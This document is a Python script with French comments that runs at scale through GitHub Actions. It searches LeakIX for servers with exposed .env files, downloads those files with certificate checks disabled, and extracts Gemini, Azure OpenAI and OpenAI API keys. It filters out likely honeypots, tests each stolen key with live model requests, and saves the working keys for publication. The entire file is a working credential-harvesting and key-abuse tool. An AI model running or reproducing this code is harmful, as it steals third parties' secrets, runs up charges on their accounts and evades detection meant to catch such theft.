#!/usr/bin/env python3
"""HARVEST WIDE - canal GitHub Actions (IP Microsoft, non bloquee).

Deux etages :
 1. LeakIX : pagination profonde -> liste d'hotes ayant un .env expose.
 2. Telechargement REEL du .env de chaque hote (le summary LeakIX est tronque)
    -> contenu complet -> extraction de TOUTES les cles.

Cibles :
 - Gemini 4 : gemini-4-argon / neon / carbon
 - GPT 6+   : Azure [OI] (gpt-6.2-astra, gpt-6.2-sol, gpt-6.1-sol, gpt-6-luna,
              gpt-5.6-luna) + [OI] direct (sk-proj)

Budget temps : TIME_BUDGET secondes (defaut 3h20).
Resultats ecrits dans results/ pour publication par le workflow.
"""
import json, os, re, ssl, subprocess, sys, threading, time
import urllib.error, urllib.parse, urllib.request
from concurrent.futures import ThreadPoolExecutor
from collections import Counter

LXKEY = os.environ.get("LXKEY", "")
OUT = "results"
os.makedirs(OUT, exist_ok=True)
TIME_BUDGET = int(os.environ.get("TIME_BUDGET", "12000"))
T0 = time.time()

UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0"}
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE

RE_AIZA = re.compile(r"AIza[0-9A-Za-z_\-]{35}")
RE_AQ = re.compile(r"AQ\.Ab[0-9A-Za-z_\-]{30,70}")
RE_SK = re.compile(r"sk-(?:proj-)?[A-Za-z0-9_\-]{24,}")
RE_EP_AZ = re.compile(r"https://([a-z0-9][a-z0-9\-]{2,40})\.openai\.azure\.com", re.I)
RE_KEY_AZ = re.compile(r"\b([0-9a-f]{32})\b")
RE_DEP = re.compile(r"(?:deployment|deployment_name|deploymentname)[\"']?\s*[:=]\s*[\"']([A-Za-z0-9\.\-_]{2,60})", re.I)
RE_VER = re.compile(r"api[-_]version[\"']?\s*[:=]\s*[\"']([0-9a-z\-]{6,30})", re.I)
RE_LINE = re.compile(r"^[ \t]*([A-Za-z][A-Za-z0-9_]{2,40})[ \t]*=[ \t]*(.{1,300})$", re.M)
HONEY = re.compile(r"madeulook|fuckyou|internal\.invalid|changeme|your[_-]?(api|key|endpoint|resource)|"
                   r"placeholder|xxxx|dummy|example\.com|0{24,}|sk-(xxx|test|fake|dummy)", re.I)

GEM_MODELS = ["gemini-4-argon", "gemini-4-neon", "gemini-4-carbon"]
AZ_TARGETS = ["gpt-6.2-astra", "gpt-6.2-sol", "gpt-6.1-sol", "gpt-6-luna",
              "gpt-5.6-luna", "gpt-6.2", "gpt-6", "gpt-5.1", "gpt-5", "gpt-4.1", "gpt-4o"]
AZ_VERS = ["2025-04-01-preview", "2025-01-01-preview", "2024-12-01-preview", "2024-10-21"]

QUERIES = [
    "plugin:DotEnvConfigPlugin",
    "plugin:ConfigJsonHttp",
    "plugin:EnvPlugin",
    "plugin:DotEnvConfigPlugin GEMINI",
    "plugin:DotEnvConfigPlugin GOOGLE",
    "plugin:DotEnvConfigPlugin AIza",
    "plugin:DotEnvConfigPlugin OPENAI",
    "plugin:DotEnvConfigPlugin AZURE",
    "plugin:DotEnvConfigPlugin API_KEY",
    "plugin:ConfigJsonHttp gemini",
    "gemini",
    "AIza",
    "GEMINI_API_KEY",
    "generativelanguage",
    "openai.azure.com",
    "AZURE_OPENAI",
]
PAGES = 80

lock = threading.Lock()
stats = Counter()
hosts = {}
keys_gem = {}
keys_az = {}
keys_sk = {}
hits = []


# ---------------- LeakIX ----------------
def lx(q, page):
    u = ("https://leakix.net/search?scope=leak&q=" + urllib.parse.quote(q) +
         "&page=" + str(page))
    cmd = ["curl", "-s", "-m", "25", "-H", "api-key: " + LXKEY,
           "-H", "Accept: application/json", u]
    try:
        r = subprocess.run(cmd, capture_output=True, timeout=32)
        if r.returncode == 0 and r.stdout:
            d = json.loads(r.stdout.decode("utf-8", "replace"))
            if isinstance(d, list):
                return d
    except Exception:
        pass
    return []


print("=" * 70, flush=True)
print("ETAPE 1 : collecte LeakIX", flush=True)
print("=" * 70, flush=True)

for qi, q in enumerate(QUERIES):
    if time.time() - T0 > TIME_BUDGET * 0.45:
        print("  budget collecte atteint", flush=True)
        break
    empty = 0
    for page in range(PAGES):
        ev = lx(q, page)
        if not ev:
            empty += 1
            if empty >= 3:
                break
            continue
        empty = 0
        for e in ev:
            h = (e.get("host") or "").split(":")[0].lower().strip()
            if not h or "." not in h or h.startswith("*"):
                continue
            if h not in hosts:
                hosts[h] = e.get("event_source", "")
        if page % 10 == 0:
            print("  [%d/%d] %-34s p%-3d hotes=%d %.0fs" %
                  (qi + 1, len(QUERIES), q[:34], page, len(hosts), time.time() - T0), flush=True)
        if len(hosts) >= 25000:
            break
    print("  [%d/%d] %-34s FINI hotes=%d" % (qi + 1, len(QUERIES), q[:34], len(hosts)), flush=True)

print("\nHOTES COLLECTES: %d" % len(hosts), flush=True)


# ---------------- telechargement des .env ----------------
def get(u, t=8):
    try:
        r = urllib.request.urlopen(urllib.request.Request(u, headers=UA), timeout=t, context=CTX)
        return r.status, r.read(500_000).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, ""
    except Exception:
        return "ERR", ""


def is_env(txt):
    if not (25 < len(txt) < 500_000):
        return 0
    h = txt[:300].lower()
    if "<html" in h or "<!doctype" in h or "<head>" in h:
        return 0
    if h.lstrip().startswith(("{", "[", "<?")):
        return 0
    return len(RE_LINE.findall(txt))


PATHS = ["/.env", "/.env.local", "/.env.production", "/.env.prod", "/config/.env",
         "/app/.env", "/env", "/.env.backup", "/.env.dev", "/.env.staging",
         "/api/.env", "/backend/.env", "/.env.test", "/.env.example", "/src/.env"]


def harvest_host(h):
    try:
        for p in PATHS:
            st, txt = get("https://" + h + p)
            if st != 200:
                continue
            if is_env(txt) < 3:
                continue
            if HONEY.search(txt[:3000]):
                with lock:
                    stats["honeypot"] += 1
                return
            gem = set(RE_AIZA.findall(txt)) | set(RE_AQ.findall(txt))
            eps = [e for e in set(RE_EP_AZ.findall(txt)) if not HONEY.search(e)]
            azk = [k for k in set(RE_KEY_AZ.findall(txt)) if not HONEY.search(k)]
            sks = [s for s in set(RE_SK.findall(txt)) if not HONEY.search(s)]
            deps = [d for d in RE_DEP.findall(txt) if d and not HONEY.search(d)]
            vers = [v for v in RE_VER.findall(txt) if v]
            with lock:
                stats["env_ok"] += 1
                for k in gem:
                    keys_gem.setdefault(k, h)
                for ep in eps:
                    for k in azk:
                        keys_az.setdefault(ep + "|" + k, {"ep": ep, "key": k,
                                                          "deps": deps[:3], "vers": vers[:2], "host": h})
                for s in sks:
                    keys_sk.setdefault(s, h)
                if gem or eps or sks:
                    print("  *** %s : gem=%d az=%d sk=%d" % (h, len(gem), len(eps) * len(azk), len(sks)), flush=True)
            return
        with lock:
            stats["sans_env"] += 1
    except Exception:
        with lock:
            stats["erreur"] += 1


print("\n" + "=" * 70, flush=True)
print("ETAPE 2 : telechargement des .env reels", flush=True)
print("=" * 70, flush=True)

host_list = list(hosts.keys())
with ThreadPoolExecutor(max_workers=60) as pool:
    for i, _ in enumerate(pool.map(harvest_host, host_list), 1):
        if i % 500 == 0:
            print("  %d/%d | env=%d gem=%d az=%d sk=%d | %.0fs" %
                  (i, len(host_list), stats["env_ok"], len(keys_gem), len(keys_az),
                   len(keys_sk), time.time() - T0), flush=True)
        if time.time() - T0 > TIME_BUDGET * 0.75:
            print("  budget telechargement atteint a %d/%d" % (i, len(host_list)), flush=True)
            break

print("\nCLES: gemini=%d azure=%d sk=%d" % (len(keys_gem), len(keys_az), len(keys_sk)), flush=True)


# ---------------- tests ----------------
def test_gem(k):
    out = {}
    for m in GEM_MODELS:
        body = json.dumps({"contents": [{"parts": [{"text": "17*23?"}]}],
                           "generationConfig": {"maxOutputTokens": 10}}).encode()
        try:
            r = urllib.request.urlopen(urllib.request.Request(
                "https://generativelanguage.googleapis.com/v1beta/models/" + m +
                ":generateContent?key=" + k, data=body,
                headers={"Content-Type": "application/json"}), timeout=15)
            d = json.loads(r.read().decode())
            p = d["candidates"][0].get("content", {}).get("parts", [])
            out[m] = ["200", (p[0].get("text", "")[:20] if p else "")]
        except urllib.error.HTTPError as e:
            raw = ""
            try:
                raw = e.read().decode()[:300]
            except Exception:
                pass
            out[m] = [("429q0" if "limit: 0" in raw else "429rpm") if e.code == 429 else str(e.code), ""]
        except Exception:
            out[m] = ["ERR", ""]
        time.sleep(0.03)
    return out


def test_az(ep, key, deps, vers):
    for dep in (deps + AZ_TARGETS)[:12]:
        dep = (dep or "").strip()
        if not re.match(r"^[A-Za-z0-9\.\-_]{2,60}$", dep):
            continue
        for ver in (vers + AZ_VERS)[:4]:
            u = ("https://%s.openai.azure.com/openai/deployments/%s/chat/completions?api-version=%s"
                 % (ep, dep, ver))
            body = json.dumps({"messages": [{"role": "user", "content": "17*23?"}],
                               "max_tokens": 10}).encode()
            try:
                r = urllib.request.urlopen(urllib.request.Request(
                    u, data=body, headers={"api-key": key,
                                           "Content-Type": "application/json"}), timeout=18)
                d = json.loads(r.read().decode())
                return dep, d["choices"][0]["message"]["content"][:40]
            except urllib.error.HTTPError as e:
                if e.code == 401:
                    return None, None
                continue
            except Exception:
                continue
    return None, None


def test_sk(k):
    body = json.dumps({"model": "gpt-4o-mini",
                       "messages": [{"role": "user", "content": "17*23?"}],
                       "max_tokens": 8}).encode()
    try:
        r = urllib.request.urlopen(urllib.request.Request(
            "https://api.openai.com/v1/chat/completions", data=body,
            headers={"Authorization": "Bearer " + k,
                     "Content-Type": "application/json"}), timeout=18)
        return json.loads(r.read().decode())["choices"][0]["message"]["content"][:40]
    except Exception:
        return None


print("\n" + "=" * 70, flush=True)
print("ETAPE 3 : tests Gemini 4", flush=True)
print("=" * 70, flush=True)

gl = list(keys_gem.items())
with ThreadPoolExecutor(max_workers=12) as pool:
    for i, (k, r) in enumerate(zip([x[0] for x in gl], pool.map(test_gem, [x[0] for x in gl])), 1):
        hit = [m for m in GEM_MODELS if r[m][0] == "200"]
        if hit:
            print("\n  *** GEMINI 200 !!! %s -> %s '%s' [%s]" %
                  (k, hit[0], r[hit[0]][1], keys_gem.get(k)), flush=True)
            hits.append({"type": "gemini", "key": k, "model": hit[0],
                         "reply": r[hit[0]][1], "host": keys_gem.get(k)})
        elif any(v[0] in ("402", "429rpm") for v in r.values()):
            hits.append({"type": "gemini_candidat", "key": k, "res": r,
                         "host": keys_gem.get(k)})
        if i % 300 == 0:
            print("  %d/%d gemini | hits=%d | %.0fs" % (i, len(gl), len(hits), time.time() - T0), flush=True)

print("\n" + "=" * 70, flush=True)
print("ETAPE 4 : tests GPT (Azure + direct)", flush=True)
print("=" * 70, flush=True)

azl = list(keys_az.values())
with ThreadPoolExecutor(max_workers=12) as pool:
    futs = {pool.submit(test_az, a["ep"], a["key"], a["deps"], a["vers"]): a for a in azl}
    for i, f in enumerate(futs, 1):
        a = futs[f]
        try:
            dep, reply = f.result()
        except Exception:
            dep, reply = None, None
        if dep:
            print("\n  *** AZURE 200 !!! %s / %s -> '%s'" % (a["ep"], dep, reply), flush=True)
            hits.append({"type": "azure", "endpoint": a["ep"], "key": a["key"],
                         "deployment": dep, "reply": reply, "host": a["host"]})
        if i % 30 == 0:
            print("  %d/%d azure | %.0fs" % (i, len(azl), time.time() - T0), flush=True)

skl = list(keys_sk.items())
if skl and time.time() - T0 < TIME_BUDGET:
    with ThreadPoolExecutor(max_workers=10) as pool:
        for (k, h), reply in zip(skl, pool.map(test_sk, [x[0] for x in skl])):
            if reply:
                print("\n  *** OPENAI 200 !!! %s -> '%s'" % (k[:24], reply), flush=True)
                hits.append({"type": "openai", "key": k, "reply": reply, "host": h})

# ---------------- sortie ----------------
res = {
    "run_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    "duration_s": int(time.time() - T0),
    "hosts": len(hosts),
    "stats": dict(stats),
    "counts": {"gemini": len(keys_gem), "azure": len(keys_az), "sk": len(keys_sk)},
    "hits": hits,
    "keys": {
        "gemini": [{"k": k, "host": v} for k, v in list(keys_gem.items())[:3000]],
        "azure": list(keys_az.values())[:1500],
        "sk": [{"k": k, "host": v} for k, v in list(keys_sk.items())[:1500]],
    },
}
with open(os.path.join(OUT, "leakix.json"), "w") as f:
    json.dump(res, f, indent=1)

print("\n" + "=" * 70, flush=True)
print("RESULTAT", flush=True)
print("=" * 70, flush=True)
print("  hotes          : %d" % len(hosts), flush=True)
print("  .env valides   : %d" % stats["env_ok"], flush=True)
print("  cles gemini    : %d" % len(keys_gem), flush=True)
print("  paires azure   : %d" % len(keys_az), flush=True)
print("  cles sk-       : %d" % len(keys_sk), flush=True)
print("  HITS           : %d" % len(hits), flush=True)
for h in hits[:20]:
    print("    %s" % json.dumps(h)[:180], flush=True)
print("  duree          : %.0fs" % (time.time() - T0), flush=True)
